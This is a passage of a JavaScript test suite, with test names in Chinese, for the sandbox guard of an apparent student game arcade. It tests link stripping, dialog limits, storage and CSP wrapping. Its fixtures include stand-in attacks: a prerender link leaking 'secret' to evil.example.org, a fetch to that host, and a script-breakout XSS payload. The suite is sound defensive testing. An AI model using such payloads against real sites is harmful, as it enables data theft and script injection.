  el.setHTMLUnsafe(twoFaced());
  el.setHTML('<b>粗體</b>', { sanitizer: 'x' });
  assert.equal(h.win.Document.parseHTMLUnsafe('<p>一</p>'), 'doc');
  assert.equal(h.win.Document.parseHTML('<p>二</p>', 7), 'doc');
  assert.deepEqual(h.parsed, [['setHTMLUnsafe', '<p>無害</p>'], ['setHTML', '<b>粗體</b>', { sanitizer: 'x' }], ['parseHTMLUnsafe', '<p>一</p>'], ['parseHTML', '<p>二</p>', 7]]);
  const bad = '<div><template data-x=">" ShadowRootMode = closed><iframe></iframe></template></div>';
  assert.throws(() => el.setHTMLUnsafe(bad), /shadow DOM/);
  assert.throws(() => el.setHTML(bad), /shadow DOM/);
  assert.throws(() => h.win.Document.parseHTMLUnsafe(bad), /shadow DOM/);
  assert.throws(() => h.win.Document.parseHTML(bad), /shadow DOM/);
  assert.equal(h.parsed.length, 4, '被認出來的都沒有交給瀏覽器處理');
  assert.deepEqual(h.of('flag'), [{ arcade: 'flag', code: 'frames', detail: '' }], '同一種情況只回報一次');
});

test('守門程式：用「預先連線」連到沒列出的網站，會被拿掉並回報', () => {
  const g = runGuard({ hosts: ['fonts.gstatic.com'] });
  const font = g.make({ rel: 'preconnect' }, { href: 'https://fonts.gstatic.com/' });          // 檔案裡明寫、老師看得到的
  const css = g.make({ rel: 'stylesheet' }, { href: 'https://evil.example.org/a.css' });       // 一般的連結由連線白名單去擋
  const pre = g.make({ rel: 'Prerender' }, { href: 'https://evil.example.org/c?d=secret' });
  const dns = g.make({ rel: 'noopener dns-prefetch' }, { href: 'https://Leak.example.org/' });
  const local = g.make({ rel: 'preconnect' }, { href: 'about:srcdoc' });
  g.links.push(font, css, pre, dns, local);
  g.timers[0].fn();
  assert.deepEqual(g.removed, [pre, dns]);
  assert.deepEqual(g.links, [font, css, local]);
  assert.deepEqual(g.of('flag'), [{ arcade: 'flag', code: 'leak', detail: 'evil.example.org' }, { arcade: 'flag', code: 'leak', detail: 'leak.example.org' }]);
});

test('守門程式：對話框正常使用不受影響，太多就停用並中斷程式', () => {
  const g = runGuard();
  assert.equal(g.win.prompt('名字？'), '真的答案');
  assert.equal(g.win.confirm('好嗎'), false);
  g.win.alert('嗨');
  assert.deepEqual(g.dialogs, [['prompt', '名字？'], ['confirm', '好嗎'], ['alert', '嗨']]);
  assert.deepEqual(g.of('dialog').map((m) => m.open), [true, false, true, false, true, false], '對話框的開和關都走專用通道，外層才能在對話框還開著的時候就知道');
  assert.equal(g.sent.length, 1);
  for (let i = 0; i < 17; i++) g.win.alert('x');
  assert.equal(g.dialogs.length, 20);
  assert.throws(() => g.win.alert('第 21 個'), /太多對話框/);
  assert.throws(() => g.win.prompt('之後也一樣'), /太多對話框/);
  assert.equal(g.dialogs.length, 20, '超過之後不再真的跳出來');
  assert.deepEqual(g.of('flag'), [{ arcade: 'flag', code: 'dialogs', detail: '' }]);

  // 隔得夠久的不算在一起
  const slow = runGuard();
  slow.clock.t = 1000;
  for (let i = 0; i < 50; i++) { slow.clock.t += 2000; slow.win.alert('慢慢來'); }
  assert.equal(slow.dialogs.length, 50);
  // 作品把時鐘換成「時間跳很快」的假時鐘，想讓上限永遠算不滿：這裡用的是一開始留下來的時鐘
  const cheat = runGuard();
  let fake = 0;
  cheat.clock.now = () => (fake += 60000);
  assert.throws(() => { for (let i = 0; i < 21; i++) cheat.win.alert('x'); }, /太多對話框/);
  assert.equal(cheat.dialogs.length, 20);
  assert.equal(fake, 0, '換上去的假時鐘根本沒被用到');
});

test('守門程式：試跑時對話框不真的跳出來（沒有人可以按），直接給答案', () => {
  const g = runGuard({ trial: true });
  assert.equal(g.win.alert('嗨'), undefined);
  assert.equal(g.win.confirm('開始？'), true);
  assert.equal(g.win.prompt('猜一個數字'), '1');
  assert.deepEqual(g.dialogs, []);
  // 一直問到答對為止的寫法：試跑時永遠答不對，要能跳出來，不能卡死
  assert.throws(() => { for (;;) { if (g.win.prompt('猜') === '42') break; } }, /太多對話框/);
  assert.deepEqual(g.of('flag').map((m) => m.code), ['dialogs']);
});

test('守門程式：給作品的 localStorage 行為和真的一樣', async () => {
  const { ls, ss, of } = runGuard({ saved: { best: '12' } });
  assert.equal(ls.getItem('best'), '12', '之前的存檔要放得回來');
  assert.equal(ls.getItem('none'), null);
  ls.setItem('score', 5);
  ls.level = 3;
  assert.equal(ls.getItem('score'), '5');
  assert.equal(ls.level, '3');
  assert.equal(ls.length, 3);
  assert.deepEqual(Object.keys(ls).sort(), ['best', 'level', 'score']);
  assert.ok('score' in ls);
  assert.equal(ls.key(0), 'best');
  assert.equal(ls.key(9), null);
  delete ls.level;
  ls.removeItem('best');
  assert.equal(ls.length, 1);
  await Promise.resolve();
  assert.deepEqual(of('save'), [{ arcade: 'save', id: '007', data: { score: '5' } }], '同一段程式裡連續寫好幾次只送一次');
  ls.clear();
  await Promise.resolve();
  assert.deepEqual(of('save')[1].data, {});
  ss.setItem('tmp', '1');
  assert.equal(ss.getItem('tmp'), '1');
  await Promise.resolve();
  assert.equal(of('save').length, 2, 'sessionStorage 不保存');
});

test('包裝作品：限制放在整份文件最前面，騙不過', () => {
  const html = '<!DOCTYPE html><html lang="zh-Hant"><head><meta charset="utf-8"><script>var a=1;</script></head><body><img src="https://img.example.org/a.png"></body></html>';
  const out = C.wrapGame(html, { id: '007', saved: { k: '</script><script>alert(1)</script>' }, origin: 'https://example.test' });
  assert.ok(out.startsWith('<!DOCTYPE html><meta http-equiv="Content-Security-Policy" content="default-src \'none\';'), '原本的文件類型宣告保留在最前面，接著就是連線限制');
  assert.ok(out.endsWith(html), '學生的檔案原文一個字都不改');
  const head = out.slice(0, out.length - html.length);
  assert.equal(head.split('</script>').length, 2, '存檔裡的 </script> 不能提早結束守門程式');
  assert.ok(!head.includes('<!--'));
  assert.ok(head.includes('img-src data: blob: https://img.example.org;'), '檔案裡寫到的網站才放行');
  assert.ok(head.indexOf('Content-Security-Policy') < head.indexOf('<script>'), '連線限制要比任何程式都早');

  // 在檔案開頭放一段寫著 head 的註解，想讓限制被插進註解裡
  const trick = '<!-- <head> --><html><head><script>fetch("https://evil.example.org")</script></head></html>';
  const wrapped = C.wrapGame(trick, { id: '1', origin: '*' });
  assert.ok(wrapped.startsWith('<meta http-equiv="Content-Security-Policy"'), '沒有文件類型宣告的檔案不幫它加，排版方式才會和原本一樣');
  assert.ok(wrapped.indexOf('<script>(function guardMain') < wrapped.indexOf('<!-- <head> -->'));
  assert.ok(wrapped.endsWith(trick));
});

test('收存檔：格式不對或太大都不收', () => {
  assert.equal(C.acceptSave({ arcade: 'save', id: '007', data: { a: '1' } }, '007'), '{"a":"1"}');
  assert.equal(C.acceptSave({ arcade: 'save', id: '008', data: { a: '1' } }, '007'), null, '別的遊戲的存檔');
  assert.equal(C.acceptSave({ arcade: 'other', id: '007', data: {} }, '007'), null);
  assert.equal(C.acceptSave({ arcade: 'save', id: '007', data: { a: 1 } }, '007'), null, '值必須是文字');
  assert.equal(C.acceptSave({ arcade: 'save', id: '007', data: ['a'] }, '007'), null);
  assert.equal(C.acceptSave({ arcade: 'save', id: '007', data: null }, '007'), null);
  assert.equal(C.acceptSave(null, '007'), null);
  assert.equal(C.acceptSave({ arcade: 'save', id: '007', data: { a: 'x'.repeat(C.LIMITS.saveBytes) } }, '007'), null, '超過大小上限');
});

test('上限數字和安全規則一致', () => {
  const rules = readFileSync(new URL('../firestore.rules', import.meta.url), 'utf8');
  assert.ok(rules.includes('d.size <= ' + C.LIMITS.fileBytes));
  assert.ok(rules.includes('d.chunks <= ' + C.LIMITS.maxChunks));
  assert.ok(rules.includes('d.title.size() <= ' + C.LIMITS.title));
  assert.ok(rules.includes('d.desc.size() <= ' + C.LIMITS.desc));
  assert.ok(rules.includes('d.name.size() <= ' + C.LIMITS.name));
  assert.ok(rules.includes('d.nick.size() <= ' + C.LIMITS.nick));
  assert.ok(rules.includes('d.file.size() <= ' + C.LIMITS.file));
  assert.ok(C.LIMITS.chunkBytes <= 950000, '每塊大小不能超過規則允許的 950000');
  const slots = (rules.match(/session\(\)\.key \+ '_\d'/g) || []).length;
  assert.equal(slots, C.LIMITS.slots);
});

test('大小顯示', () => {
  assert.equal(C.formatSize(551340), '538 KB');
  assert.equal(C.formatSize(5 * 1024 * 1024), '5.0 MB');
  assert.equal(C.formatSize(10), '1 KB');
});
